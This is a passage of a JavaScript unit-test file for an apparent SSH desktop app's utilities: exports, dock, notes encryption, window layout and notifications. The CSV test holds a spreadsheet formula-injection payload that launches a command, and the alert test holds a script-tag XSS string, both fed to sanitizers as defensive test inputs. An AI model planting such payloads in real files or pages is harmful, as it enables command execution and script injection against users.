    { id: 'prof-test-2', name: 'MySQL Node', engine: 'mysql', port: 3306 },
  ]);
  assert.equal(arrayResult.valid, true);
  assert.equal(arrayResult.profiles.length, 2);
  assert.equal(arrayResult.droppedCount, 2);

  // 7. sanitizeCsvCell & exportRowsToCsv - CSV Injection / Formula Execution Defense
  assert.equal(dbUtils.sanitizeCsvCell('Normal Text'), '"Normal Text"');
  assert.equal(dbUtils.sanitizeCsvCell('With "quotes"'), '"With ""quotes"""');
  // Formula injection prefix neutralized with leading single quote
  assert.equal(dbUtils.sanitizeCsvCell("=cmd|' /C calc'!A0"), '"\'=cmd|\' /C calc\'!A0"');
  assert.equal(dbUtils.sanitizeCsvCell('+SUM(1,2)'), '"\'+SUM(1,2)"');
  assert.equal(dbUtils.sanitizeCsvCell('-100'), '"\'-100"');
  assert.equal(dbUtils.sanitizeCsvCell('@special'), '"\'@special"');

  const csvRows = [
    { id: 1, name: 'Alice', notes: '=1+1' },
    { id: 2, name: 'Bob', notes: 'Safe text' },
  ];
  const exportedCsv = dbUtils.exportRowsToCsv(['id', 'name', 'notes'], csvRows);
  assert.match(exportedCsv, /"id","name","notes"/);
  assert.match(exportedCsv, /"1","Alice","'=1\+1"/);
  assert.match(exportedCsv, /"2","Bob","Safe text"/);

  // 8. exportRowsToJson & exportRowsToSqlInsert
  const jsonExport = dbUtils.exportRowsToJson(csvRows, false);
  assert.equal(jsonExport, JSON.stringify(csvRows));

  const sqlInserts = dbUtils.exportRowsToSqlInsert('users', ['id', 'name'], [{ id: 10, name: "O'Conner" }], 'postgresql');
  assert.equal(sqlInserts, `INSERT INTO "users" ("id", "name") VALUES (10, 'O''Conner');`);

  // 9. formatDatabaseSize - Metrics formatting
  assert.equal(dbUtils.formatDatabaseSize(0), '0 B');
  assert.equal(dbUtils.formatDatabaseSize(1024), '1.0 KB');
  assert.equal(dbUtils.formatDatabaseSize(1048576 * 2.5), '2.5 MB');
  assert.equal(dbUtils.formatDatabaseSize(1073741824 * 10), '10.0 GB');
});

test('Start Bar, Dock & Taskbar shell utilities: app registry, dynamic running app resolution, magnification physics, auto-hide hysteresis, telemetry clamping, and Launchpad 2D navigation', async () => {
  // 1. ALL_SHELL_APPS & SHELL_APPS_MAP - Central application registry integrity
  assert.equal(dockUtils.ALL_SHELL_APPS.length, 24);
  const ids = dockUtils.ALL_SHELL_APPS.map(a => a.id);
  const uniqueIds = new Set(ids);
  assert.equal(uniqueIds.size, 24);
  assert.ok(uniqueIds.has('terminal'));
  assert.ok(uniqueIds.has('notes'));
  assert.ok(uniqueIds.has('settings'));
  assert.ok(uniqueIds.has('automation'));
  assert.ok(uniqueIds.has('database'));

  for (const app of dockUtils.ALL_SHELL_APPS) {
    assert.ok(app.id && typeof app.id === 'string');
    assert.ok(app.label && typeof app.label === 'string');
    assert.ok(app.category && typeof app.category === 'string');
    assert.ok(app.tileBg && typeof app.tileBg === 'string');
    assert.ok(dockUtils.SHELL_APPS_MAP[app.id] !== undefined);
  }

  // 2. validatePinnedDockApps - Schema validation, deduplication, unknown dropping
  const validPinned = ['terminal', 'files', 'editor', 'notes'];
  const res1 = dockUtils.validatePinnedDockApps(validPinned);
  assert.equal(res1.valid, true);
  assert.deepEqual(res1.pinned, validPinned);

  // Duplicates and unknown IDs scrubbed
  const dirtyPinned = ['terminal', 'TERMINAL', 'unknown_malicious_app', 'files', 'terminal', 'settings'];
  const res2 = dockUtils.validatePinnedDockApps(dirtyPinned);
  assert.equal(res2.valid, true);
  assert.deepEqual(res2.pinned, ['terminal', 'files']);

  // Invalid payload fallback
  assert.equal(dockUtils.validatePinnedDockApps(null).valid, false);
  assert.equal(dockUtils.validatePinnedDockApps([]).valid, false);
  assert.equal(dockUtils.validatePinnedDockApps('not an array').valid, false);
  assert.deepEqual(dockUtils.DEFAULT_DAILY_USE_APPS, ['terminal', 'files', 'editor', 'monitor', 'docker', 'database', 'ssh']);
  assert.deepEqual(dockUtils.DEFAULT_PINNED_DOCK_APPS, dockUtils.DEFAULT_DAILY_USE_APPS);
  assert.deepEqual(dockUtils.validatePinnedDockApps(null).pinned, dockUtils.DEFAULT_DAILY_USE_APPS);
  assert.deepEqual(dockUtils.validatePinnedDockApps([]).pinned, dockUtils.DEFAULT_DAILY_USE_APPS);

  // 3. resolveDockApps - Pinned apps + ephemeral running unpinned apps & window counts
  const pinnedList = ['terminal', 'files'];
  const mockWindows = [
    { appId: 'terminal', focused: true, minimized: false },
    { appId: 'terminal', focused: false, minimized: false },
    { appId: 'notes', focused: false, minimized: true }, // unpinned running app!
  ];
  const resolved = dockUtils.resolveDockApps(pinnedList, mockWindows);
  assert.equal(resolved.length, 3); // 2 pinned + 1 unpinned running
  
  // Terminal (pinned, 2 open windows, active)
  const termItem = resolved.find(r => r.id === 'terminal');
  assert.ok(termItem);
  assert.equal(termItem.isPinned, true);
  assert.equal(termItem.isOpen, true);
  assert.equal(termItem.isActive, true);
  assert.equal(termItem.openCount, 2);

  // Files (pinned, 0 open windows)
  const filesItem = resolved.find(r => r.id === 'files');
  assert.ok(filesItem);
  assert.equal(filesItem.isPinned, true);
  assert.equal(filesItem.isOpen, false);
  assert.equal(filesItem.openCount, 0);

  // Notes (unpinned, 1 minimized window)
  const notesItem = resolved.find(r => r.id === 'notes');
  assert.ok(notesItem);
  assert.equal(notesItem.isPinned, false);
  assert.equal(notesItem.isOpen, true);
  assert.equal(notesItem.hasMinimized, true);
  assert.equal(notesItem.isActive, false);
  assert.equal(notesItem.openCount, 1);

  // 4. calculateDockMagnification - Fluid macOS cosine wave physics
  assert.equal(dockUtils.calculateDockMagnification(5, null), 1.0);
  assert.equal(dockUtils.calculateDockMagnification(5, -1), 1.0);

  // Exact hovered item reaches max scale
  const centerScale = dockUtils.calculateDockMagnification(5, 5, 1.32, 2);
  assert.equal(centerScale, 1.32);

  // Immediate neighbor smoothly magnified
  const neighborScale = dockUtils.calculateDockMagnification(4, 5, 1.32, 2);
  assert.ok(neighborScale > 1.15 && neighborScale < 1.32);

  // Distant item outside spread returns unscaled 1.0
  const distantScale = dockUtils.calculateDockMagnification(1, 5, 1.32, 2);
  assert.equal(distantScale, 1.0);

  // 5. clampAutoHideBoundary - Edge sensor hysteresis
  const winHeight = 1080;
  // Initially hidden: only triggers inside 12px from bottom
  assert.equal(dockUtils.clampAutoHideBoundary(1075, winHeight, false, 12, 120), true);
  assert.equal(dockUtils.clampAutoHideBoundary(1050, winHeight, false, 12, 120), false);

  // Currently visible: stays visible inside 120px exit distance
  assert.equal(dockUtils.clampAutoHideBoundary(1000, winHeight, true, 12, 120), true);
  assert.equal(dockUtils.clampAutoHideBoundary(900, winHeight, true, 12, 120), false);

  // Invalid boundary values safe
  assert.equal(dockUtils.clampAutoHideBoundary(NaN, winHeight, false), false);
  assert.equal(dockUtils.clampAutoHideBoundary(500, 0, false), false);

  // 6. clampTelemetryMetric - Safe CPU/RAM metric display
  assert.equal(dockUtils.clampTelemetryMetric(42), 42);
  assert.equal(dockUtils.clampTelemetryMetric('88.7'), 89);
  assert.equal(dockUtils.clampTelemetryMetric(150), 100);
  assert.equal(dockUtils.clampTelemetryMetric(-15), 0);
  assert.equal(dockUtils.clampTelemetryMetric(NaN), 0);
  assert.equal(dockUtils.clampTelemetryMetric(null), 0);
  assert.equal(dockUtils.clampTelemetryMetric('corrupt-str'), 0);

  // 7. filterLauncherApps - Search and category filtering
  const allApps = dockUtils.ALL_SHELL_APPS;
  assert.equal(dockUtils.filterLauncherApps(allApps, '', 'All').length, 24);
  
  const devopsOnly = dockUtils.filterLauncherApps(allApps, '', 'DevOps');
  assert.ok(devopsOnly.every(a => a.category === 'DevOps'));
  assert.ok(devopsOnly.some(a => a.id === 'docker'));

  const searchTerm = dockUtils.filterLauncherApps(allApps, 'cert', 'All');
  assert.equal(searchTerm.length, 1);
  assert.equal(searchTerm[0].id, 'ssl');

  // 8. getAdjacentNavIndex - 2D grid navigation math
  const total = 24;
  const cols = 6;
  assert.equal(dockUtils.getAdjacentNavIndex(0, 'right', total, cols), 1);
  assert.equal(dockUtils.getAdjacentNavIndex(1, 'left', total, cols), 0);
  assert.equal(dockUtils.getAdjacentNavIndex(0, 'down', total, cols), 6);
  assert.equal(dockUtils.getAdjacentNavIndex(6, 'up', total, cols), 0);
  // Boundary clamping
  assert.equal(dockUtils.getAdjacentNavIndex(23, 'right', total, cols), 23);
  assert.equal(dockUtils.getAdjacentNavIndex(0, 'up', total, cols), 0);
});

test('Notes & Markdown Studio utility suite: schema validation, PBKDF2/AES-256-GCM encryption round-trip, markdown tokenization, task toggling, and multi-format exports', async () => {
  // 1. extractNoteTitle & extractNoteSnippet
  assert.equal(notesUtils.extractNoteTitle('# Server Maintenance Plan\nDetails here...'), 'Server Maintenance Plan');
  assert.equal(notesUtils.extractNoteTitle('### Database Cluster Migration'), 'Database Cluster Migration');
  assert.equal(notesUtils.extractNoteTitle(''), 'Untitled Note');
  assert.equal(notesUtils.extractNoteSnippet('# Heading\nLine 1\nLine 2'), 'Line 1 Line 2');

  // 2. calculateNoteStats
  const sampleMd = '# Title\nHere is a note with five words.\n- [ ] Task 1\n- [x] Task 2 completed';
  const stats = notesUtils.calculateNoteStats(sampleMd);
  assert.equal(stats.lines, 4);
  assert.ok(stats.words >= 9);
  assert.equal(stats.tasksTotal, 2);
  assert.equal(stats.tasksCompleted, 1);
  assert.equal(stats.readingTimeMinutes, 1);

  // 3. toggleTaskInMarkdown
  const initialTaskText = '- [ ] Deploy to production\n- [x] Run test suite';
  const toggled0 = notesUtils.toggleTaskInMarkdown(initialTaskText, 0);
  assert.match(toggled0, /- \[x\] Deploy to production/);
  const toggled1 = notesUtils.toggleTaskInMarkdown(toggled0, 1);
  assert.match(toggled1, /- \[ \] Run test suite/);

  // 4. parseMarkdownBlocks
  const codeDoc = '# Heading\n```bash\necho "hello"\n```\n- [ ] Do it\n> Quote text';
  const blocks = notesUtils.parseMarkdownBlocks(codeDoc);
  assert.equal(blocks[0].type, 'heading');
  assert.equal(blocks[0].level, 1);
  assert.equal(blocks[1].type, 'code_block');
  assert.equal(blocks[1].language, 'bash');
  assert.equal(blocks[1].content, 'echo "hello"');
  assert.equal(blocks[2].type, 'task_item');
  assert.equal(blocks[2].isCompleted, false);
  assert.equal(blocks[3].type, 'blockquote');

  // 5. validateNotesPayload & validateFoldersPayload
  const rawNotes = [
    { id: 'n1', title: 'Note 1', body: 'body 1' },
    { id: 'n1', title: 'Duplicate' }, // duplicate id dropped
    { invalid: true }
  ];
  const validatedNotes = notesUtils.validateNotesPayload(rawNotes);
  assert.equal(validatedNotes.length, 1);
  assert.equal(validatedNotes[0].id, 'n1');
  assert.equal(validatedNotes[0].folderId, 'snippets');

  const rawFolders = [
    { id: 'custom-1', name: 'My Custom Folder' }
  ];
  const validatedFolders = notesUtils.validateFoldersPayload(rawFolders);
  assert.ok(validatedFolders.some(f => f.id === 'all'));
  assert.ok(validatedFolders.some(f => f.id === 'custom-1'));

  // 6. filterNotes
  const testNotes = [
    { id: '1', folderId: 'deployments', title: 'Kubernetes rollout', body: 'kubectl apply -f app.yaml' },
    { id: '2', folderId: 'snippets', title: 'PostgreSQL backup', body: 'pg_dump -U postgres dbname' }
  ];
  assert.equal(notesUtils.filterNotes(testNotes, 'all', 'kubectl').length, 1);
  assert.equal(notesUtils.filterNotes(testNotes, 'deployments', '').length, 1);
  assert.equal(notesUtils.filterNotes(testNotes, 'snippets', 'kubectl').length, 0);

  // 7. formatNoteTimestamp
  assert.equal(notesUtils.formatNoteTimestamp(''), '—');
  const nowIso = new Date().toISOString();
  assert.equal(notesUtils.formatNoteTimestamp(nowIso), 'Just now');

  // 8. Isomorphic AES-256-GCM Encryption & Decryption Round-trip
  const secretNotes = [
    { id: 'sec-1', folderId: 'security', title: 'Production DB Password', body: 'SuperSecret123!', updatedAt: nowIso }
  ];
  const passphrase = 'MasterVaultPassword2026!';
  const encryptedBundle = await notesUtils.encryptNotesBackup(secretNotes, passphrase);
  assert.match(encryptedBundle, /sshdesktop-notes-aes256gcm-v2/);
  assert.match(encryptedBundle, /"salt":/);
  assert.match(encryptedBundle, /"iv":/);
  assert.match(encryptedBundle, /"data":/);

  // Decrypt with correct passphrase
  const decrypted = await notesUtils.decryptNotesBackup(encryptedBundle, passphrase);
  assert.equal(decrypted.length, 1);
  assert.equal(decrypted[0].title, 'Production DB Password');
  assert.equal(decrypted[0].body, 'SuperSecret123!');

  // Decrypt with wrong passphrase must fail
  await assert.rejects(
    async () => await notesUtils.decryptNotesBackup(encryptedBundle, 'WrongPassword123!'),
    /Decryption failed/
  );

  // Short passphrase reject
  await assert.rejects(
    async () => await notesUtils.encryptNotesBackup(secretNotes, 'short'),
    /at least 8 characters/
  );

  // 9. Multi-Format Exports
  const singleMd = notesUtils.exportNoteToMarkdown(secretNotes[0]);
  assert.match(singleMd, /title: "Production DB Password"/);
  assert.match(singleMd, /SuperSecret123!/);

  const combinedMd = notesUtils.exportNotesToCombinedMarkdown(secretNotes);
  assert.match(combinedMd, /# Production DB Password/);

  const jsonExport = notesUtils.exportNotesToJson(secretNotes);
  const parsedJson = JSON.parse(jsonExport);
  assert.equal(parsedJson.schema, 'sshdesktop-notes-json-v1');
  assert.equal(parsedJson.count, 1);
});

test('Application Window Layout & Workspace Geometry utility suite: usable desktop area, boundary clamping, cascade, horizontal/vertical/grid tiling, Aero Snap, z-index compaction, rebalancing, and presets', () => {
  // 1. calculateUsableDesktopArea
  const standardArea = layoutUtils.calculateUsableDesktopArea({ w: 1920, h: 1080 });
  assert.equal(standardArea.top, 32);
  assert.equal(standardArea.left, 0);
  assert.equal(standardArea.width, 1920);
  assert.equal(standardArea.height, 1080 - 32 - 76);
  assert.equal(standardArea.bottom, 1080 - 76);

  const autoHideArea = layoutUtils.calculateUsableDesktopArea({ w: 1920, h: 1080 }, { autoHideDock: true });
  assert.equal(autoHideArea.height, 1080 - 32);

  const leftDockArea = layoutUtils.calculateUsableDesktopArea({ w: 1920, h: 1080 }, { dockPosition: 'left' });
  assert.equal(leftDockArea.left, 68);
  assert.equal(leftDockArea.width, 1920 - 68);

  // 2. clampWindowDimensions
  const clampedSize = layoutUtils.clampWindowDimensions(2500, 1500, standardArea);
  assert.equal(clampedSize.width, standardArea.width);
  assert.equal(clampedSize.height, standardArea.height);

  const minClamped = layoutUtils.clampWindowDimensions(200, 100, standardArea);
  assert.equal(minClamped.width, layoutUtils.MIN_WINDOW_WIDTH);
  assert.equal(minClamped.height, layoutUtils.MIN_WINDOW_HEIGHT);

  // 3. clampWindowCoordinates
  const clampedCoords = layoutUtils.clampWindowCoordinates(2500, 1500, 850, 600, standardArea);
  assert.ok(clampedCoords.x <= standardArea.right - 80);
  assert.ok(clampedCoords.y <= standardArea.bottom - 40);
  assert.ok(clampedCoords.y >= standardArea.top);

  // 4. calculateCascadeLayout
  const mockWindows = [
    { id: 'w1', appId: 'terminal', x: 100, y: 100, width: 850, height: 600, minimized: false, maximized: false },
    { id: 'w2', appId: 'editor', x: 150, y: 150, width: 850, height: 600, minimized: false, maximized: false },
    { id: 'w3', appId: 'monitor', x: 200, y: 200, width: 850, height: 600, minimized: false, maximized: false },
  ];
  const cascaded = layoutUtils.calculateCascadeLayout(mockWindows, standardArea, 34);
  assert.equal(cascaded.length, 3);
  assert.equal(cascaded[1].x - cascaded[0].x, 34);
  assert.equal(cascaded[1].y - cascaded[0].y, 34);
  assert.equal(cascaded[2].x - cascaded[1].x, 34);
  assert.equal(cascaded[2].y - cascaded[1].y, 34);

  // 5. calculateTileHorizontalLayout
  const horizTiled = layoutUtils.calculateTileHorizontalLayout(mockWindows, standardArea);
  assert.equal(horizTiled.length, 3);
  assert.equal(horizTiled[0].x, standardArea.left);
  assert.equal(horizTiled[0].width, standardArea.width);
  assert.ok(horizTiled[1].y > horizTiled[0].y);

  // 6. calculateTileVerticalLayout
  const vertTiled = layoutUtils.calculateTileVerticalLayout(mockWindows, standardArea);
  assert.equal(vertTiled.length, 3);
  assert.equal(vertTiled[0].y, standardArea.top);
  assert.equal(vertTiled[0].height, standardArea.height);
  assert.ok(vertTiled[1].x > vertTiled[0].x);

  // 7. calculateTileGridLayout
  const fourWindows = [
    ...mockWindows,
    { id: 'w4', appId: 'logs', x: 250, y: 250, width: 850, height: 600, minimized: false, maximized: false }
  ];
  const gridTiled = layoutUtils.calculateTileGridLayout(fourWindows, standardArea);
  assert.equal(gridTiled.length, 4);
  // Row 0
  assert.equal(gridTiled[0].x, standardArea.left);
  assert.equal(gridTiled[0].y, standardArea.top);
  assert.ok(gridTiled[1].x > gridTiled[0].x);
  assert.equal(gridTiled[1].y, standardArea.top);
  // Row 1
  assert.equal(gridTiled[2].x, standardArea.left);
  assert.ok(gridTiled[2].y > gridTiled[0].y);
  assert.ok(gridTiled[3].x > gridTiled[2].x);

  // 8. calculateAeroSnapLayout
  const maxSnap = layoutUtils.calculateAeroSnapLayout('maximize', standardArea);
  assert.equal(maxSnap.x, standardArea.left);
  assert.equal(maxSnap.y, standardArea.top);
  assert.equal(maxSnap.width, standardArea.width);
  assert.equal(maxSnap.height, standardArea.height);

  const leftSnap = layoutUtils.calculateAeroSnapLayout('left', standardArea);
  assert.equal(leftSnap.x, standardArea.left);
  assert.equal(leftSnap.width, Math.floor(standardArea.width / 2));

  const rightSnap = layoutUtils.calculateAeroSnapLayout('right', standardArea);
  assert.equal(rightSnap.x, standardArea.left + Math.floor(standardArea.width / 2));

  const quadSnap = layoutUtils.calculateAeroSnapLayout('top-left', standardArea);
  assert.equal(quadSnap.x, standardArea.left);
  assert.equal(quadSnap.y, standardArea.top);
  assert.equal(quadSnap.width, Math.floor(standardArea.width / 2));
  assert.equal(quadSnap.height, Math.floor(standardArea.height / 2));

  // 9. normalizeZIndices
  const sparseZWindows = [
    { id: '1', zIndex: 99999 },
    { id: '2', zIndex: 50 },
    { id: '3', zIndex: 1200 }
  ];
  const normalized = layoutUtils.normalizeZIndices(sparseZWindows);
  assert.equal(normalized.find(w => w.id === '2').zIndex, 100);
  assert.equal(normalized.find(w => w.id === '3').zIndex, 101);
  assert.equal(normalized.find(w => w.id === '1').zIndex, 102);

  // 10. rebalanceOffscreenWindows
  const offscreenWindows = [
    { id: 'lost', appId: 'terminal', x: 2500, y: 1500, width: 850, height: 600, minimized: false, maximized: false }
  ];
  const rebalanced = layoutUtils.rebalanceOffscreenWindows(offscreenWindows, standardArea);
  assert.ok(rebalanced[0].x <= standardArea.right - 80);
  assert.ok(rebalanced[0].y <= standardArea.bottom - 40);

  // 11. Workspace Presets (devops & sre)
  const devopsPreset = layoutUtils.WORKSPACE_PRESETS.devops;
  assert.ok(devopsPreset);
  const devopsGeometries = layoutUtils.buildPresetWindowGeometries(devopsPreset, standardArea);
  assert.equal(devopsGeometries.length, 2);
  assert.equal(devopsGeometries[0].appId, 'terminal');
  assert.equal(devopsGeometries[1].appId, 'editor');

  const srePreset = layoutUtils.WORKSPACE_PRESETS.sre;
  assert.ok(srePreset);
  const sreGeometries = layoutUtils.buildPresetWindowGeometries(srePreset, standardArea);
  assert.equal(sreGeometries.length, 4);

  // 12. validateWorkspaceLayoutsPayload & JSON Export/Import
  const rawLayouts = {
    'Incident Layout': [
      { id: 'w1', appId: 'terminal', x: 0, y: 32, width: 900, height: 600 },
      { invalid: true }
    ],
    '': [] // empty name dropped
  };
  const validatedLayouts = layoutUtils.validateWorkspaceLayoutsPayload(rawLayouts);
  assert.ok(validatedLayouts['Incident Layout']);
  assert.equal(validatedLayouts['Incident Layout'].length, 1);
  assert.equal(validatedLayouts['Incident Layout'][0].appId, 'terminal');

  const exported = layoutUtils.exportWorkspaceLayoutsToJson(validatedLayouts);
  assert.match(exported, /Incident Layout/);
  const imported = layoutUtils.importWorkspaceLayoutsFromJson(exported);
  assert.equal(imported['Incident Layout'].length, 1);
});

test('Alert Popup & Notification Studio utility suite: factory validation, severity classification, XSS defense, queue clamping, relative timestamps, audio synth safety, and audit exports', () => {
  // 1. sanitizeAlertText
  assert.equal(alertUtils.sanitizeAlertText('<b>Error!</b> <script>alert(1)</script>'), 'bError!/b scriptalert(1)/script');
  assert.equal(alertUtils.sanitizeAlertText(''), '');

  // 2. createNotification
  const notif = alertUtils.createNotification(
    'Connection Lost',
    'SSH socket closed unexpectedly by remote peer',
    'error',
    { duration: 8000, actionLabel: 'Reconnect', actionId: 'reconnect-srv', source: 'ssh-transport' }
  );
  assert.equal(notif.type, 'error');
  assert.equal(notif.title, 'Connection Lost');
  assert.equal(notif.duration, 8000);
  assert.equal(notif.actionLabel, 'Reconnect');
  assert.equal(notif.source, 'ssh-transport');
  assert.equal(notif.read, false);
  assert.ok(notif.id.startsWith('alert-'));

  // Default title fallback
  const fallbackNotice = alertUtils.createNotification('', 'Disk usage at 92%', 'warning');
  assert.equal(fallbackNotice.title, 'System Warning');
  assert.equal(fallbackNotice.type, 'warning');

  // 3. formatNotificationTimestamp
  const now = Date.now();
  assert.equal(alertUtils.formatNotificationTimestamp(0), '—');
  assert.equal(alertUtils.formatNotificationTimestamp(now - 5000, now), 'Just now');
  assert.equal(alertUtils.formatNotificationTimestamp(now - 45000, now), '45s ago');
  assert.equal(alertUtils.formatNotificationTimestamp(now - 180000, now), '3m ago');
  assert.equal(alertUtils.formatNotificationTimestamp(now - 7200000, now), '2h ago');
  assert.equal(alertUtils.formatNotificationTimestamp(now - 86400000 * 3, now), '3d ago');

  // 4. clampNotificationQueue
  const oversizedList = Array.from({ length: 150 }, (_, i) => ({
    id: `n-${i}`,
    title: `Notification ${i}`,
    message: 'msg',
    type: 'info',
    timestamp: now - i,
    read: false
  }));
  const clamped = alertUtils.clampNotificationQueue(oversizedList, 100);
  assert.equal(clamped.length, 100);
  assert.equal(clamped[0].id, 'n-0');

  // 5. deriveActiveToasts with deduplication verification
  const dismissedSet = new Set(['n-0', 'n-2']);
  const activeToasts = alertUtils.deriveActiveToasts(clamped, dismissedSet, 5);
  assert.equal(activeToasts.length, 5);
  assert.equal(activeToasts[0].id, 'n-1');
  assert.equal(activeToasts[1].id, 'n-3');

  // Verify duplicate content toast suppression
  const duplicatedQueue = [
    { id: 'dup-1', title: 'Disk Full', message: '/dev/sda1 at 99%', type: 'error', timestamp: now, read: false },
    { id: 'dup-2', title: 'Disk Full', message: '/dev/sda1 at 99%', type: 'error', timestamp: now - 100, read: false },
    { id: 'dup-3', title: 'Backup OK', message: 'All volumes backed up', type: 'success', timestamp: now, read: false },
  ];
  const deduplicatedToasts = alertUtils.deriveActiveToasts(duplicatedQueue, new Set(), 5);
  assert.equal(deduplicatedToasts.length, 2);
  assert.equal(deduplicatedToasts[0].id, 'dup-1');
  assert.equal(deduplicatedToasts[1].id, 'dup-3');

  // 6. filterNotifications
  const sampleNotifications = [
    { id: '1', title: 'Unauthorized sudo attempt', message: 'User guest tried sudo', type: 'error', timestamp: now, read: false, source: 'auth.log' },
    { id: '2', title: 'High RAM usage', message: 'Memory at 88%', type: 'warning', timestamp: now, read: false, source: 'monitor' },
    { id: '3', title: 'Docker container started', message: 'Container nginx-prod is up', type: 'success', timestamp: now, read: true, source: 'docker' },
    { id: '4', title: 'Session started', message: 'Connected to web-01', type: 'info', timestamp: now, read: true, source: 'session' },
  ];

  assert.equal(alertUtils.filterNotifications(sampleNotifications, 'error').length, 1);
  assert.equal(alertUtils.filterNotifications(sampleNotifications, 'warning').length, 1);
  assert.equal(alertUtils.filterNotifications(sampleNotifications, 'all', 'nginx').length, 1);
  assert.equal(alertUtils.filterNotifications(sampleNotifications, 'all', 'auth.log').length, 1);
  assert.equal(alertUtils.filterNotifications(sampleNotifications, 'all', 'nonexistent').length, 0);

  // 7. calculateNotificationStats
  const stats = alertUtils.calculateNotificationStats(sampleNotifications);
  assert.equal(stats.total, 4);
  assert.equal(stats.unread, 2);
  assert.equal(stats.errors, 1);
  assert.equal(stats.warnings, 1);

  // 8. playAlertChime (Must run safely without throwing in headless Node environment)
  assert.doesNotThrow(() => {
    alertUtils.playAlertChime('error');
    alertUtils.playAlertChime('warning');
    alertUtils.playAlertChime('success');
    alertUtils.playAlertChime('info');
  });

  // 9. exportNotificationsAuditLog
  const auditJson = alertUtils.exportNotificationsAuditLog(sampleNotifications, 'prod-bastion-01');
  const parsedAudit = JSON.parse(auditJson);
  assert.equal(parsedAudit.schema, 'sshdesktop-audit-alerts-v1');
  assert.equal(parsedAudit.host, 'prod-bastion-01');
  assert.equal(parsedAudit.totalRecords, 4);
  assert.equal(parsedAudit.events[0].title, 'Unauthorized sudo attempt');

  // 10. Universal Application Notification Pipeline (notifyApp, notifySuccess, notifyError, notifyWarning, notifyInfo)
  const receivedDirectEvents = [];
  globalThis.window.__sshdesktop_add_notification = (item) => {
    receivedDirectEvents.push(item);
  };

  const initialDispatchedCount = dispatchedEvents.length;

  const successId = alertUtils.notifySuccess('Nginx reverse proxy reloaded', undefined, 'Services');
  assert.ok(successId.startsWith('alert-'));
  assert.equal(receivedDirectEvents.length, 1);
  assert.equal(receivedDirectEvents[0].type, 'success');
  assert.equal(receivedDirectEvents[0].title, 'Services Success');
  assert.equal(receivedDirectEvents[0].message, 'Nginx reverse proxy reloaded');
  assert.equal(dispatchedEvents.length, initialDispatchedCount + 1);
  assert.equal(dispatchedEvents[dispatchedEvents.length - 1].type, 'sshdesktop:notify');
  assert.equal(dispatchedEvents[dispatchedEvents.length - 1].detail.source, 'Services');
  assert.equal(dispatchedEvents[dispatchedEvents.length - 1].detail.__handled, true);

  const errorId = alertUtils.notifyError('Out of memory killed process', 'Fatal Crash', 'Docker');
  assert.ok(errorId.startsWith('alert-'));
  assert.equal(receivedDirectEvents.length, 2);
  assert.equal(receivedDirectEvents[1].type, 'error');
  assert.equal(receivedDirectEvents[1].title, 'Fatal Crash');
  assert.equal(receivedDirectEvents[1].source, 'Docker');

  const warnId = alertUtils.notifyWarning('CPU temperature threshold exceeded 85C', undefined, 'Hardware');
  assert.ok(warnId.startsWith('alert-'));
  assert.equal(receivedDirectEvents[2].type, 'warning');
  assert.equal(receivedDirectEvents[2].title, 'Hardware Warning');

  const infoId = alertUtils.notifyInfo('Snapshot created', undefined, 'Storage');
  assert.ok(infoId.startsWith('alert-'));
  assert.equal(receivedDirectEvents[3].type, 'info');
  assert.equal(receivedDirectEvents[3].title, 'Storage');

  // Explicit ID preservation
  const explicitNotif = alertUtils.createNotification('Custom', 'Explicit ID test', 'info', { id: 'custom-alert-id-123' });
  assert.equal(explicitNotif.id, 'custom-alert-id-123');

  // Clean up mock hook
  delete globalThis.window.__sshdesktop_add_notification;

  // 11. Native Notification trigger & permission safety in Node environment
  assert.doesNotThrow(() => {
    alertUtils.triggerNativeDesktopNotification('Test Title', 'Test Message', 'success');
    alertUtils.triggerNativeDesktopNotification('Error Title', 'Fatal error occurred', 'error');
  });

  const permPromise = alertUtils.requestNativeNotificationPermission();
  assert.ok(permPromise instanceof Promise);
  permPromise.then(granted => {
    assert.strictEqual(typeof granted, 'boolean');
  });
});

test('enterprise bug audit & fixes: tree state preservation, ownership parser, upload rename, and notification safety', async () => {
  // 1. Tree state preservation (getOpenFolderPaths)
  const mockTree = [
    {
      name: 'src',
      path: '/app/src',
      isDir: true,
      isOpen: true,
      children: [
        {
          name: 'components',
          path: '/app/src/components',
          isDir: true,
          isOpen: true,
          children: [
            { name: 'Button.tsx', path: '/app/src/components/Button.tsx', isDir: false },
          ],
        },
        {
          name: 'utils',
          path: '/app/src/utils',
          isDir: true,
          isOpen: false,
          children: [],
        },
      ],
    },
    {
      name: 'package.json',
      path: '/app/package.json',
      isDir: false,
    },
  ];

  const openPaths = editorTreeUtils.getOpenFolderPaths(mockTree);
  assert.equal(openPaths.size, 2);
  assert.ok(openPaths.has('/app/src'));
  assert.ok(openPaths.has('/app/src/components'));
  assert.ok(!openPaths.has('/app/src/utils'));

  // 2. Ownership parsing (parseOwnerGroup)
  const parsedRoot = editorTreeUtils.parseOwnerGroup('root:root');
  assert.equal(parsedRoot.user, 'root');
  assert.equal(parsedRoot.group, 'root');

  const parsedWww = editorTreeUtils.parseOwnerGroup('www-data:nginx');
  assert.equal(parsedWww.user, 'www-data');
  assert.equal(parsedWww.group, 'nginx');

  const parsedSingle = editorTreeUtils.parseOwnerGroup('deploy');
  assert.equal(parsedSingle.user, 'deploy');
  assert.equal(parsedSingle.group, 'deploy');

  const parsedEmpty = editorTreeUtils.parseOwnerGroup('');
  assert.equal(parsedEmpty.user, '');
  assert.equal(parsedEmpty.group, '');

  // 3. Upload duplicate conflict rename (getNextAvailableUploadName)
  const existingFiles = new Set(['photo.png', 'photo (1).png', 'config.json']);
  const rename1 = editorTreeUtils.getNextAvailableUploadName('photo.png', existingFiles);
  assert.equal(rename1, 'photo (2).png');

  const rename2 = editorTreeUtils.getNextAvailableUploadName('readme.md', existingFiles);
  assert.equal(rename2, 'readme.md');

  // 4. Safe notification invocation in tauri-bridge
  assert.doesNotThrow(async () => {
    await bridge.sendDesktopNotification('Upload Complete', 'Uploaded 3 files');
  });
});
